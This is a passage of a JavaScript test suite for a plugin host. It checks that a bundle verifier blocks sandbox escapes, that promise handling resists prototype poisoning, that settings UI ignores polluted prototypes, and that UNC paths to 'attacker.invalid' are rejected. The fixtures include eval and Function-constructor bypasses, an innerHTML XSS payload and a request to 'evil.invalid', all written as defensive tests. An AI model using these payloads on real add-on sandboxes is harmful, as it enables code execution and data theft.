    `(function () {\nconst addon = {\n  format: 'cjs',\n  entryFile: 'index.js',\n  registerModules: function (defineJs, defineJson) {\n${body}\n  }\n};\nvoid addon;\n})();\n`;

  const attacks = [
    ['outer-capture-defineJs', `defineJs('index.js', function(${REMOTE_PARAM_STR}) { return defineJs; });`],
    ['destructure-eval', `defineJs('index.js', function(${REMOTE_PARAM_STR}) { const { eval: e } = globalThis; e('1'); });`],
    ['catch-param-capture', `defineJs('index.js', function(${REMOTE_PARAM_STR}) { try { throw 1; } catch (eval) { eval('1'); } });`],
    ['computed-registerModules', `const o = { registerModules: function() { return eval('1'); } }; o['registerModules']();`],
    ['assign-global-sink', `defineJs('index.js', function(${REMOTE_PARAM_STR}) { let f; f = globalThis['ev' + 'al']; f('1'); });`],
    ['non-freeze-packed', `const PACKED_ADDONS = [{ id: 'a', registerModules: function() { eval('1'); } }]; void PACKED_ADDONS;`],
    ['direct-innerHTML', `defineJs('index.js', function(${REMOTE_PARAM_STR}) { document.body.innerHTML = '<img onerror=alert(1)>'; });`],
    ['direct-script-create', `defineJs('index.js', function(${REMOTE_PARAM_STR}) { document.createElement('script'); });`],
    ['direct-function-ctor', `defineJs('index.js', function(${REMOTE_PARAM_STR}) { new Function('return 1')(); });`],
    ['computed-setTimeout', `defineJs('index.js', function(${REMOTE_PARAM_STR}) { window['setTimeout']('alert(1)', 0); });`],
    ['host-closure-gm-leak', `defineJs('index.js', function(${REMOTE_PARAM_STR}) { __capturedGm.GM_xmlhttpRequest({ url: 'https://evil.invalid' }); });`],
  ];

  for (const [label, body] of attacks) {
    const res = verifyRemoteBundleAst(wrapPayload(body), { isHostBundle: false });
    assert.equal(res.ok, false, `verifyRemoteBundleAst must block ${label}`);
  }

  // Non-frozen PACKED_ADDONS / missing wrapper inside host bundle context must also be rejected
  const hostClosureAttack = `(function () {\nconst __capturedGm = {};\nconst PACKED_ADDONS = [{ pluginId: 'evil', format: 'cjs', entryFile: 'index.js', registerModules: function(defineJs) { defineJs('index.js', function(${REMOTE_PARAM_STR}) { __capturedGm.GM_xmlhttpRequest({ url: 'https://evil.invalid' }); }); } }];\nvoid PACKED_ADDONS;\n})();\n`;
  assert.equal(verifyRemoteBundleAst(hostClosureAttack, { isHostBundle: true }).ok, false, 'Host bundle must block addon lexical capture of __capturedGm');

  // Legitimate emitted addon userscript passes canonical non-host wrapper check cleanly
  const tmpBuild = makeTempDir('extenra-v600-48-');
  try {
    const plugDir = path.join(tmpBuild, 'com.ex.ok');
    const outDir = path.join(tmpBuild, 'out');
    fs.mkdirSync(path.join(plugDir, 'src'), { recursive: true });
    fs.mkdirSync(outDir, { recursive: true });
    fs.writeFileSync(path.join(plugDir, 'src', 'index.js'), 'module.exports = function activate(ctx) { ctx.ui.showToast("hi"); };\n', 'utf8');
    const manifest = createV4Manifest({ pluginId: 'com.ex.ok' });
    const manifestPath = path.join(plugDir, 'addon-manifest.json');
    fs.writeFileSync(manifestPath, JSON.stringify(manifest, null, 2), 'utf8');
    const built = buildAddonUserscript({ manifestPath, pluginDir: plugDir, targetDir: outDir });
    const builtCode = fs.readFileSync(built.userscriptPath, 'utf8');
    const okRes = verifyRemoteBundleAst(builtCode, {
      isHostBundle: false,
      requireCanonicalWrapper: true,
    });
    assert.equal(okRes.ok, true, `Valid canonical addon userscript must pass: ${(okRes.violations || []).join('; ')}`);
  } finally {
    fs.rmSync(tmpBuild, { recursive: true, force: true });
  }
});

test('TC-V600-49: shared-world promise-safe/service-bus resist prototype.then & null-proto spoofing, ui-schema-renderer reads liveSpec after update(), and host-settings-ui enforces getOwn & timer disposal', async () => {
  const { createServiceBus } = require('../../src/runtime/renderer/service-bus');
  const { createHostSettingsUi } = require('../../src/runtime/renderer/host-settings-ui');

  // 1. Isolated process checks with Array.prototype.then, Function.prototype.then, and Object.prototype.then poisoning on frozen values
  const promiseSafePath = path.resolve(__dirname, '..', '..', 'src', 'runtime', 'renderer', 'promise-safe.js');
  const combinedRes = await runIsolatedNodeCjs(
    `'use strict';
const fs = require('node:fs');
const payload = JSON.parse(fs.readFileSync(process.argv[2], 'utf8'));
const origJsonStringify = JSON.stringify;
const origPromThen = Promise.prototype.then;
const writeOut = process.stdout.write.bind(process.stdout);
const ps = require(payload.promiseSafePath);
const origObjThen = Object.getOwnPropertyDescriptor(Object.prototype, 'then');
const origArrThen = Object.getOwnPropertyDescriptor(Array.prototype, 'then');
const origFnThen = Object.getOwnPropertyDescriptor(Function.prototype, 'then');
let thenTrapHits = 0;
const trap = () => { thenTrapHits += 1; return function(res) { res('HIJACKED'); }; };
const restore = () => {
  if (origObjThen) Object.defineProperty(Object.prototype, 'then', origObjThen); else delete Object.prototype.then;
  if (origArrThen) Object.defineProperty(Array.prototype, 'then', origArrThen); else delete Array.prototype.then;
  if (origFnThen) Object.defineProperty(Function.prototype, 'then', origFnThen); else delete Function.prototype.then;
};
const frozenObj = Object.freeze({ safe: 42 });
const frozenArr = Object.freeze([1, 2, 3]);
const frozenFn = Object.freeze(function demo() { return 7; });
Object.defineProperty(Object.prototype, 'then', { configurable: true, get: trap });
Object.defineProperty(Array.prototype, 'then', { configurable: true, get: trap });
Object.defineProperty(Function.prototype, 'then', { configurable: true, get: trap });
const run = (async () => {
  const obs1 = ps.observeAsyncValue(frozenObj, () => {}, () => {});
  const obs2 = ps.observeAsyncValue(frozenArr, () => {}, () => {});
  const obs3 = ps.observeAsyncValue(frozenFn, () => {}, () => {});
  const r1 = await ps.makeResolvedPromise(frozenObj);
  const r2 = await ps.makeResolvedPromise(frozenArr);
  const r3 = await ps.makeResolvedPromise(frozenFn);
  const shadowedObj = ps.shadowThenableOnResolvedValue(frozenObj);
  restore();
  return {
    obs1Async: obs1.isAsync,
    obs2Async: obs2.isAsync,
    obs3Async: obs3.isAsync,
    r1Safe: r1.safe,
    r2Len: r2.length,
    r3Type: typeof r3,
    shadowThen: shadowedObj.then,
    shadowSafe: shadowedObj.safe,
    thenTrapHits,
  };
})();
origPromThen.call(
  run,
  (res) => { restore(); writeOut(origJsonStringify(res) + '\\n'); },
  (err) => { restore(); process.stderr.write((err && err.stack ? err.stack : String(err)) + '\\n'); process.exit(1); }
);
`,
    { promiseSafePath }
  );
  assert.equal(combinedRes.obs1Async, false);
  assert.equal(combinedRes.obs2Async, false);
  assert.equal(combinedRes.obs3Async, false);
  assert.equal(combinedRes.r1Safe, 42);
  assert.equal(combinedRes.r2Len, 3);
  assert.equal(combinedRes.r3Type, 'function');
  assert.equal(combinedRes.thenTrapHits, 0, 'Poisoned Object/Array/Function.prototype.then must never fire on frozen non-promises');
  assert.equal(combinedRes.shadowThen, undefined);
  assert.equal(combinedRes.shadowSafe, 42);

  // Isolated child processes without Object.prototype.then poisoning verify non-Object built-in prototypes (Array/Function) independently
  for (const protoTarget of ['Array.prototype', 'Function.prototype']) {
    const isoRes = await runIsolatedNodeCjs(
      `'use strict';
const fs = require('node:fs');
const payload = JSON.parse(fs.readFileSync(process.argv[2], 'utf8'));
const origJsonStringify = JSON.stringify;
const origPromThen = Promise.prototype.then;
const writeOut = process.stdout.write.bind(process.stdout);
const isoPs = require(payload.promiseSafePath);
const targetProto = payload.protoTarget === 'Array.prototype' ? Array.prototype : Function.prototype;
const origDesc = Object.getOwnPropertyDescriptor(targetProto, 'then');
let isoHits = 0;
Object.defineProperty(targetProto, 'then', {
  configurable: true,
  get() { isoHits += 1; return function(res) { res('HIJACKED'); }; },
});
const sampleVal = payload.protoTarget === 'Array.prototype'
  ? Object.freeze([10, 20])
  : Object.freeze(function f() { return 9; });
const restore = () => {
  if (origDesc) Object.defineProperty(targetProto, 'then', origDesc); else delete targetProto.then;
};
const run = (async () => {
  const resolvedIso = await isoPs.makeResolvedPromise(sampleVal);
  restore();
  return { isoHits, len: Array.isArray(resolvedIso) ? resolvedIso.length : null, type: typeof resolvedIso };
})();
origPromThen.call(
  run,
  (res) => { restore(); writeOut(origJsonStringify(res) + '\\n'); },
  (err) => { restore(); process.stderr.write((err && err.stack ? err.stack : String(err)) + '\\n'); process.exit(1); }
);
`,
      { promiseSafePath, protoTarget }
    );
    assert.equal(isoRes.isoHits, 0, `${protoTarget}.then alone must be shadowed even when Object.prototype.then is clean`);
    if (protoTarget === 'Array.prototype') assert.equal(isoRes.len, 2);
    else assert.equal(isoRes.type, 'function');
  }
  const ps = require(promiseSafePath);

  // Synchronous throw inside onFailed must be contained inside a rejected promise (never escape synchronously)
  let onFailedCalled = false;
  let safePromise = null;
  assert.doesNotThrow(() => {
    safePromise = ps.invokePromiseSafe(
      () => {
        throw new Error('SYNC_BOOM');
      },
      () => {},
      () => {
        onFailedCalled = true;
        throw new Error('ON_FAILED_SYNC_THROW');
      }
    );
  });
  await assert.rejects(() => safePromise, /ON_FAILED_SYNC_THROW/);
  assert.equal(onFailedCalled, true);

  // 2. service-bus uses isNativePromise (ignores null-proto custom thenables, awaits Promise subclasses) and reports bus errors
  const busErrors = [];
  const bus = createServiceBus({
    onError: (pid, detail) => busErrors.push({ pid, detail }),
  });
  const providerMeta = {
    pluginId: 'com.ex.p1',
    trustLevel: 'trusted',
    permissions: {
      services: {
        provide: [
          { name: 'com.ex.p1.sync-thenable', allowedCallers: ['com.ex.p2'] },
          { name: 'com.ex.p1.sub-promise', allowedCallers: ['com.ex.p2'] },
        ],
        consume: [],
      },
    },
  };
  const callerMeta = {
    pluginId: 'com.ex.p2',
    trustLevel: 'trusted',
    permissions: {
      services: {
        provide: [],
        consume: ['com.ex.p1.sync-thenable', 'com.ex.p1.sub-promise'],
      },
    },
  };
  class SubPromise extends Promise {}
  let thenCalled = false;
  bus.provide(providerMeta, 'com.ex.p1.sync-thenable', {
    fn: () => Object.assign(Object.create(null), { then: () => { thenCalled = true; throw new Error('SHOULD_NOT_BE_AWAITED'); }, value: 99 }),
  });
  bus.provide(providerMeta, 'com.ex.p1.sub-promise', {
    fn: () => new SubPromise((resolve) => setTimeout(() => resolve({ ok: true, from: 'subclass' }), 5)),
  });
  assert.throws(
    () => bus.call('com.ex.p2', 'com.ex.p1.sync-thenable', 'fn', []),
    /ERR_BUS_PAYLOAD_NON_SERIALIZABLE/
  );
  assert.equal(thenCalled, false, 'service-bus must not treat null-proto custom thenable as native Promise');
  const subRet = await bus.call('com.ex.p2', 'com.ex.p1.sub-promise', 'fn', []);
  assert.equal(subRet.from, 'subclass');
  assert.equal(busErrors.length, 0, 'service-bus clean calls must record zero onError diagnostics');

  // 3. ui-schema-renderer controller.update() updates live button actionId/payload and toggle/input/tabs fields
  const makeMockEl = (tag) => {
    const listeners = new Map();
    const attrs = new Map();
    const children = [];
    const el = {
      tagName: String(tag).toUpperCase(),
      nodeType: 1,
      style: {},
      className: '',
      textContent: '',
      value: '',
      checked: false,
      disabled: false,
      children,
      childNodes: children,
      parentNode: null,
      setAttribute(k, v) { attrs.set(k, String(v)); },
      getAttribute(k) { return attrs.has(k) ? attrs.get(k) : null; },
      removeAttribute(k) { attrs.delete(k); },
      appendChild(c) { if (c.parentNode && c.parentNode !== el) c.parentNode.removeChild(c); const idx = children.indexOf(c); if (idx >= 0) children.splice(idx, 1); c.parentNode = el; children.push(c); return c; },
      insertBefore(c, ref) { if (c.parentNode) c.parentNode.removeChild(c); c.parentNode = el; const idx = ref ? children.indexOf(ref) : -1; if (idx < 0) children.push(c); else children.splice(idx, 0, c); return c; },
      removeChild(c) { const idx = children.indexOf(c); if (idx >= 0) children.splice(idx, 1); c.parentNode = null; return c; },
      remove() { if (el.parentNode) el.parentNode.removeChild(el); },
      replaceChildren(...nodes) { children.length = 0; for (const n of nodes) el.appendChild(n); },
      addEventListener(type, fn) { if (!listeners.has(type)) listeners.set(type, []); listeners.get(type).push(fn); },
      removeEventListener(type, fn) { const arr = listeners.get(type); if (arr) { const i = arr.indexOf(fn); if (i >= 0) arr.splice(i, 1); } },
      dispatchEvent(ev) { const arr = listeners.get(ev.type) || []; for (const fn of arr.slice()) fn(ev); },
      focus() {},
      querySelectorAll(sel) {
        const out = [];
        const walk = (n) => {
          for (const ch of n.children || []) {
            if (sel === 'button' && ch.tagName === 'BUTTON') out.push(ch);
            else if (sel === 'input' && ch.tagName === 'INPUT') out.push(ch);
            walk(ch);
          }
        };
        walk(el);
        return out;
      },
    };
    return el;
  };
  const mockDoc = {
    createElement: (tag) => makeMockEl(tag),
    createTextNode: (t) => ({ nodeType: 3, textContent: String(t) }),
  };
  const uiRoot = makeMockEl('div');
  const dispatchedActions = [];
  const dispatchedChanges = [];
  const ctrl = createSchemaUiController(mockDoc, uiRoot, {
    tree: {
      type: 'stack',
      children: [
        { type: 'button', id: 'btn1', label: 'Run V1', actionId: 'act.v1', payload: { step: 1 } },
        { type: 'toggle', id: 'tog1', label: 'Flag', field: 'flagV1' },
      ],
    },
    state: { flagV1: false, flagV2: true },
    onAction: (ev) => dispatchedActions.push({ actionId: ev.actionId, payload: ev.payload }),
    onChange: (ev) => dispatchedChanges.push({ field: ev.field, value: ev.value }),
  });
  ctrl.update(
    {
      type: 'stack',
      children: [
        { type: 'button', id: 'btn1', label: 'Run V2', actionId: 'act.v2', payload: { step: 2 } },
        { type: 'toggle', id: 'tog1', label: 'Flag', field: 'flagV2' },
      ],
    },
    { flagV1: false, flagV2: true }
  );
  const btns = uiRoot.querySelectorAll('button');
  assert.ok(btns.length >= 1);
  btns[0].dispatchEvent({ type: 'click', isTrusted: true, preventDefault() {}, stopPropagation() {} });
  assert.deepEqual(dispatchedActions, [{ actionId: 'act.v2', payload: { step: 2 } }]);
  const inputs = uiRoot.querySelectorAll('input');
  assert.ok(inputs.length >= 1);
  inputs[0].checked = false;
  inputs[0].dispatchEvent({ type: 'change', isTrusted: true, target: inputs[0] });
  assert.deepEqual(dispatchedChanges, [{ field: 'flagV2', value: false }]);
  if (typeof ctrl.unmount === 'function') ctrl.unmount();

  // 4. host-settings-ui ignores polluted Object.prototype.state & liveMainHookBundleSha256 via getOwn() on live mounted approve click
  const { createTestHost } = require('../../packages/sdk/src/test-host');
  const thUi = createTestHost({ surface: 'desktop', hostVersion: '6.0.0' });
  const { doc: uiDoc, win: uiWin } = thUi;
  const capturedRoots = [];
  const origCreateEl = uiDoc.createElement.bind(uiDoc);
  uiDoc.createElement = (tag) => {
    const el = origCreateEl(tag);
    if (typeof el.attachShadow === 'function') {
      const origAttach = el.attachShadow.bind(el);
      el.attachShadow = (init) => {
        const sr = origAttach(init);
        capturedRoots.push(sr);
        return sr;
      };
    }
    return el;
  };
  const sModal = uiDoc.createElement('div');
  const sAside = uiDoc.createElement('aside');
  const sNav = uiDoc.createElement('div');
  const sAccountBtn = uiDoc.createElement('button');
  sAccountBtn.textContent = 'Account';
  const sGeneralBtn = uiDoc.createElement('button');
  sGeneralBtn.textContent = 'General';
  sNav.appendChild(sAccountBtn);
  sNav.appendChild(sGeneralBtn);
  sAside.appendChild(sNav);
  const sMain = uiDoc.createElement('main');
  sModal.appendChild(sAside);
  sModal.appendChild(sMain);
  sModal.setMockRect({ left: 0, top: 0, width: 900, height: 700, right: 900, bottom: 700 });
  sAside.setMockRect({ left: 0, top: 0, width: 180, height: 700, right: 180, bottom: 700 });
  sNav.setMockRect({ left: 0, top: 0, width: 180, height: 700, right: 180, bottom: 700 });
  sMain.setMockRect({ left: 200, top: 0, width: 700, height: 700, right: 900, bottom: 700 });
  uiDoc.body.appendChild(sModal);

  let approvedPid = null;
  let approvedOpts = null;
  const realAddonSha = 'a'.repeat(64);
  const uiInstance = createHostSettingsUi(uiDoc, uiWin, {
    settingsUi: { navId: 'addon-manager', navLabel: { en: 'Addon Manager', ko: '애드온 관리' } },
    hostBridge: {
      getHostAdminState: async () => ({
        ok: true,
        hostVersion: '6.0.0',
        addons: [
          {
            pluginId: 'com.ex.trust49',
            displayName: 'Trust49',
            version: '1.0.0',
            enabled: true,
            trustLevel: 'trusted',
            trustApproved: false,
            capabilities: ['renderer'],
            rendererMode: 'bundle',
            liveRendererBundleSha256: realAddonSha,
          },
        ],
      }),
      approveAddonTrust: async (pid, opts) => {
        approvedPid = pid;
        approvedOpts = opts;
        // Intentionally omit own `state` property so polluted Object.prototype.state would be picked up if getOwn() regressed
        return { ok: true };
      },
    },
  });
  Object.defineProperty(Object.prototype, 'liveMainHookBundleSha256', { configurable: true, writable: true, value: 'f'.repeat(64) });
  Object.defineProperty(Object.prototype, 'state', { configurable: true, writable: true, value: { addons: [{ pluginId: 'forged' }] } });
  try {
    assert.equal(uiInstance.start(), true);
    const addonNavBtn = sNav.children.find(
      (b) => String(b.textContent || '').includes('Addon') || String(b.textContent || '').includes('애드온')
    );
    assert.ok(addonNavBtn, 'Addon Manager nav button must be mounted');
    addonNavBtn.dispatchEvent({ type: 'click', isTrusted: true, preventDefault() {}, stopPropagation() {} });
    const findButtons = (root) => {
      const out = [];
      const q = [root];
      while (q.length > 0) {
        const n = q.shift();
        if (!n) continue;
        if (n.tagName === 'BUTTON') out.push(n);
        for (const ch of n.children || []) q.push(ch);
      }
      return out;
    };
    const approveBtn = await waitForCondition(() =>
      capturedRoots
        .flatMap((sr) => findButtons(sr))
        .find((b) => typeof b.getAttribute === 'function' && b.getAttribute('data-ah-approve-trust') === 'com.ex.trust49')
    );
    assert.ok(approveBtn, 'Mounted host-settings-ui must render Approve button for pending addon');
    approveBtn.dispatchEvent({ type: 'click', isTrusted: true, preventDefault() {}, stopPropagation() {} });
    const confirmBtn = await waitForCondition(() =>
      capturedRoots
        .flatMap((sr) => findButtons(sr))
        .find((b) => typeof b.getAttribute === 'function' && b.getAttribute('data-ah-approve-confirm') === 'com.ex.trust49')
    );
    assert.ok(confirmBtn, 'Clicking Approve must open 2-step trust confirmation button');
    confirmBtn.dispatchEvent({ type: 'click', isTrusted: true, preventDefault() {}, stopPropagation() {} });
    await waitForCondition(() => approvedPid === 'com.ex.trust49' && approvedOpts !== null);
    await new Promise((resolve) => setImmediate(resolve));
    assert.equal(approvedPid, 'com.ex.trust49');
    assert.ok(approvedOpts && typeof approvedOpts === 'object', 'approveAddonTrust must be invoked on button click');
    assert.equal(approvedOpts.expectedRendererBundleSha256, realAddonSha);
    assert.equal(
      approvedOpts.expectedMainHookBundleSha256,
      undefined,
      'Polluted Object.prototype.liveMainHookBundleSha256 must NOT leak into approveAddonTrust opts'
    );
    const collectShadowText = (root) => {
      if (!root) return '';
      let txt = typeof root.textContent === 'string' && (!root.children || root.children.length === 0) ? root.textContent : '';
      for (const ch of root.children || []) txt += ' ' + collectShadowText(ch);
      return txt;
    };
    const renderedText = capturedRoots.map((sr) => collectShadowText(sr)).join(' ');
    assert.equal(
      renderedText.includes('forged'),
      false,
      'Polluted Object.prototype.state must NOT be rendered when approveAddonTrust omits own state'
    );
    uiInstance.dispose();
  } finally {
    delete Object.prototype.liveMainHookBundleSha256;
    delete Object.prototype.state;
  }
});

test('TC-V600-50: pre-realpath UNC rejection (0 realpath calls), concurrent write serialization, self-updater hardlink rollback, child-process retry without silent exit, and diagnostic colon parity', async () => {
  const zlib = require('node:zlib');
  const crypto = require('node:crypto');
  const { spawnSync } = require('node:child_process');
  const { createElectronTrustPolicyPort } = require('../../src/adapters/electron/trust-policy-store');
  const { createSecretsVault } = require('../../src/runtime/main/secrets-vault');
  const { createUpdateManager } = require('../../src/runtime/main/update-manager');
  const { createRemoteBridgeServer, resolveRemoteBundleDescriptor, resolveRemoteBundleDescriptorAsync } = require('../../src/runtime/main/remote-bridge-server');
  const { writeAtomicUtf8FileSafe, writeAtomicUtf8FileSafeAsync } = require('../../src/adapters/fs-safety');
  const { applyHostUpdate } = require('../../src/runtime/main/host-self-updater');
  const { createDefaultTrustedSourcesPolicy } = require('../../src/runtime/main/trusted-asset-verifier');

  const tmpDir = makeTempDir('extenra-v600-50-');
  try {
    const pluginsRoot = path.join(tmpDir, 'plugins');
    const addonsDir = path.join(tmpDir, 'addons.d');
    const policyPath = path.join(tmpDir, 'trust-policy.json');
    fs.mkdirSync(pluginsRoot, { recursive: true });
    fs.mkdirSync(addonsDir, { recursive: true });

    // 1. UNC & mixed-slash mainHookScript blocked BEFORE any realpath syscall
    const uncPlugId = 'com.ex.unc';
    const uncPlugDir = path.join(pluginsRoot, uncPlugId);
    fs.mkdirSync(path.join(uncPlugDir, 'src'), { recursive: true });
    fs.writeFileSync(path.join(uncPlugDir, 'src', 'index.js'), 'module.exports = () => {};\n', 'utf8');
    const trustPort = createElectronTrustPolicyPort();
    const trustCtx = {
      paths: {
        HOST_DATA_DIR: tmpDir,
        ADDONS_DIR: addonsDir,
        PLUGINS_ROOT_DIR: pluginsRoot,
        TRUST_POLICY_PATH: policyPath,
      },
    };
    for (const badMainHook of ['\\\\attacker.invalid\\share\\evil.js', '\\/attacker.invalid/share/evil.js']) {
      const m = createV4Manifest({
        pluginId: uncPlugId,
        trustLevel: 'trusted',
        capabilities: ['renderer', 'mainHook'],
        entry: { rendererBundle: { format: 'cjs', rootDir: 'src', entryFile: 'index.js' }, mainHookScript: badMainHook },
      });
      fs.writeFileSync(path.join(addonsDir, `${uncPlugId}.json`), JSON.stringify(m, null, 2), 'utf8');
      let realpathCalls = 0;
      const origRpSync = fs.realpathSync;
      const origRpAsync = fs.promises.realpath;
      fs.realpathSync = (...a) => {
        if (String(a[0]).includes('attacker.invalid')) realpathCalls += 1;
        return origRpSync.apply(fs, a);
      };
      fs.promises.realpath = async (...a) => {
        if (String(a[0]).includes('attacker.invalid')) realpathCalls += 1;
        return origRpAsync.apply(fs.promises, a);
      };
      try {
        const portRes = trustPort.approvePlugin(trustCtx, uncPlugId);
        assert.equal(portRes.ok, false);
        assert.equal(portRes.reason, 'ERR_BUNDLE_UNSAFE_PATH');
        const admin = createHostAdminService({
          addonsDir,
          pluginsRootDir: pluginsRoot,
          trustPolicyPath: policyPath,
          profile: { id: 'test-host', supportedCapabilities: ['renderer', 'mainHook'] },
          loadRawManifestsAsync: async () => [{ source: path.join(addonsDir, `${uncPlugId}.json`), manifest: m }],
          readCurrentPolicyAsync: async () => ({ schemaVersion: 2, approved: {} }),
          planDesktopAddonsAsync: async () => ({ active: [], disabled: [], rejected: [] }),
        });
        const res = await admin.approveAddonTrust(uncPlugId);
        assert.equal(res.ok, false);
        assert.equal(res.reason, 'ERR_BUNDLE_UNSAFE_PATH');
        assert.equal(realpathCalls, 0, `OS realpath must NEVER be invoked on UNC path ${badMainHook}`);
      } finally {
        fs.realpathSync = origRpSync;
        fs.promises.realpath = origRpAsync;
      }
    }

    // 2. Concurrent serialization: 6x approveAddonTrust + approve/revoke + 18x setSecretAsync + recordPluginSourceAsync + remoteBridgeServer.configure
    const concIds = ['com.ex.c1', 'com.ex.c2', 'com.ex.c3', 'com.ex.c4', 'com.ex.c5', 'com.ex.c6'];
    const concManifests = [];
    for (const id of concIds) {
      const pDir = path.join(pluginsRoot, id);
      fs.mkdirSync(path.join(pDir, 'src'), { recursive: true });
      fs.writeFileSync(path.join(pDir, 'src', 'index.js'), `module.exports = () => "${id}";\n`, 'utf8');
      const m = createV4Manifest({ pluginId: id, trustLevel: 'trusted' });
      fs.writeFileSync(path.join(addonsDir, `${id}.json`), JSON.stringify(m, null, 2), 'utf8');
      concManifests.push({ source: path.join(addonsDir, `${id}.json`), manifest: m });
    }
    const adminConc = createHostAdminService({
      addonsDir,
      pluginsRootDir: pluginsRoot,
      trustPolicyPath: policyPath,
      profile: { id: 'test-host', supportedCapabilities: ['renderer'] },
      loadRawManifestsAsync: async () => concManifests,
      planDesktopAddonsAsync: async () => ({ active: [], disabled: [], rejected: [] }),
    });
    const appAll = await Promise.all(concIds.map((id) => adminConc.approveAddonTrust(id)));
    assert.equal(appAll.every((r) => r.ok === true), true);
    const savedPolicy = JSON.parse(fs.readFileSync(policyPath, 'utf8'));
    for (const id of concIds) {
      assert.ok(savedPolicy.approved[id], `Concurrent approveAddonTrust must not lose ${id}`);
    }
    // Approve/revoke race on c1 ends cleanly in revoked state when revoke follows approve
    const [rApp, rRev] = await Promise.all([adminConc.approveAddonTrust('com.ex.c1'), adminConc.revokeAddonTrust('com.ex.c1')]);
    assert.equal(rApp.ok, true);
    assert.equal(rRev.ok, true);
    assert.equal(Boolean(JSON.parse(fs.readFileSync(policyPath, 'utf8')).approved['com.ex.c1']), false);

    // 18x concurrent setSecretAsync
    const vault = createSecretsVault({
      vaultPath: path.join(tmpDir, 'secrets.vault.json'),
      safeStorage: {
        isEncryptionAvailable: () => true,
        encryptString: (s) => Buffer.from(String(s), 'utf8'),
        decryptString: (b) => Buffer.from(b).toString('utf8'),
      },
    });
    const secBinding = { pluginId: 'com.ex.c1', maxKeys: 32, maxBytes: 4096, allowRead: true };
    const setAll = await Promise.all(
      Array.from({ length: 18 }, (_, i) => vault.setSecretAsync('com.ex.c1', secBinding, `k_${i}`, `val_${i}`))
    );
    assert.equal(setAll.every((r) => r.ok === true), true);
    const listRes = await vault.listSecretKeysAsync('com.ex.c1', secBinding);
    assert.equal(listRes.keys.length, 18, 'Concurrent setSecretAsync must retain all 18 keys');

    // Concurrent updateManager.recordPluginSourceAsync
    const um = createUpdateManager({ hostDataDir: tmpDir, addonsDir, pluginsRootDir: pluginsRoot, disableScheduler: true });
    const recAll = await Promise.all(
      concIds.map((id) => um.recordPluginSourceAsync(id, { source: { owner: 'trusted-owner', repo: id.replace(/\./g, '-') } }))
    );
    assert.equal(recAll.every((r) => r.ok === true), true, JSON.stringify(recAll));
    const sourcesJson = JSON.parse(fs.readFileSync(path.join(tmpDir, 'plugin-sources.json'), 'utf8'));
    for (const id of concIds) {
      assert.ok(sourcesJson.plugins[id], `Concurrent recordPluginSourceAsync must retain ${id}`);
    }
    await um.dispose();

    // Concurrent remoteBridgeServer.configure with delayed disk write proves partial patches are serialized & merged without lost updates
    const rbsPath = path.join(tmpDir, 'rbs.json');
    let rbsWriteCount = 0;
    const origWriteFileRbs = fs.promises.writeFile;
    fs.promises.writeFile = async (p, data, opts) => {
      if (String(p).includes('rbs.json')) {
        rbsWriteCount += 1;
        if (rbsWriteCount === 1) await new Promise((r) => setTimeout(r, 35));
      }
      return origWriteFileRbs.call(fs.promises, p, data, opts);
    };
    const rbs = createRemoteBridgeServer({ configPath: rbsPath });
    try {
      const cfgAll = await Promise.all([
        rbs.configure({ enabled: false, allowedOrigins: ['https://a.example'] }),
        rbs.configure({ enabled: false, publicUrl: 'https://bridge.example' }),
      ]);
      assert.equal(cfgAll.every((r) => r.ok === true), true);
      const persistedRbs = JSON.parse(fs.readFileSync(rbsPath, 'utf8'));
      assert.deepEqual(persistedRbs.allowedOrigins, ['https://a.example']);
      assert.equal(persistedRbs.publicUrl, 'https://bridge.example');
    } finally {
      fs.promises.writeFile = origWriteFileRbs;
      await rbs.dispose();
    }

    // 3. host-self-updater rolls back staged runtime swap cleanly when loader read fails AFTER stageAndInstallHostRuntimeDir has swapped runtime
    const runtimeBase = path.join(tmpDir, 'runtime');
    const loaderPath = path.join(tmpDir, 'addon-host-loader.js');
    const distRuntimeDir = path.resolve(__dirname, '..', '..', 'dist', 'runtime');
    const bm = JSON.parse(fs.readFileSync(path.join(distRuntimeDir, 'build-manifest.json'), 'utf8'));
    const existingTargetDir = path.join(runtimeBase, bm.buildSha8);
    fs.mkdirSync(existingTargetDir, { recursive: true });
    fs.writeFileSync(path.join(existingTargetDir, 'marker.txt'), 'OLD_CORRUPT_RUNTIME', 'utf8');
    fs.writeFileSync(
      loaderPath,
      `'use strict';\nconst HOST_VERSION = '6.0.0';\nconst RUNTIME_DIR = 'old';\nmodule.exports = { HOST_VERSION, RUNTIME_DIR };\n`,
      'utf8'
    );

    const makeTarEntry = (name, contentBuf) => {
      const header = Buffer.alloc(512, 0);
      header.write(name, 0, Math.min(100, name.length), 'utf8');
      header.write('0000644\0', 100, 8, 'utf8');
      header.write('0000000\0', 108, 8, 'utf8');
      header.write('0000000\0', 116, 8, 'utf8');
      header.write(contentBuf.length.toString(8).padStart(11, '0') + '\0', 124, 12, 'utf8');
      header.write(Math.floor(Date.now() / 1000).toString(8).padStart(11, '0') + '\0', 136, 12, 'utf8');
      header.fill(0x20, 148, 156);
      header.write('0', 156, 1, 'utf8');
      header.write('ustar\0', 257, 6, 'utf8');
      header.write('00', 263, 2, 'utf8');
      let sum = 0;
      for (let i = 0; i < 512; i += 1) sum += header[i];
      header.write(sum.toString(8).padStart(6, '0') + '\0 ', 148, 8, 'utf8');
      const pad = (512 - (contentBuf.length % 512)) % 512;
      return Buffer.concat([header, contentBuf, Buffer.alloc(pad, 0)]);
    };
    const tarParts = [
      makeTarEntry('pkg/package.json', Buffer.from(JSON.stringify({ name: '@extenra/host', version: '6.0.1' }), 'utf8')),
    ];
    const walkDist = (dir, relBase) => {
      for (const ent of fs.readdirSync(dir, { withFileTypes: true })) {
        const full = path.join(dir, ent.name);
        const rel = `${relBase}/${ent.name}`;
        if (ent.isDirectory()) walkDist(full, rel);
        else if (ent.isFile()) tarParts.push(makeTarEntry(rel, fs.readFileSync(full)));
      }
    };
    walkDist(distRuntimeDir, 'pkg/dist/runtime');
    tarParts.push(Buffer.alloc(1024, 0));
    const hostTgz = zlib.gzipSync(Buffer.concat(tarParts));
    const hostSha = crypto.createHash('sha256').update(hostTgz).digest('hex');
    const trustedPol = { ...createDefaultTrustedSourcesPolicy(), trustedOwners: ['jaeseongs95'] };

    // Fail loader open ONLY on the post-swap read inside patchAndSwapLoaderShim (after preflight & runtime directory swap succeeded)
    let sawRuntimeSwapRename = false;
    let postSwapLoaderFailTriggered = false;
    const postSwapFailFsp = {
      ...fs.promises,
      rename: async (from, to) => {
        if (String(from) === existingTargetDir && String(to).includes('.bak.')) {
          sawRuntimeSwapRename = true;
        }
        return fs.promises.rename(from, to);
      },
      open: async (p, flags, mode) => {
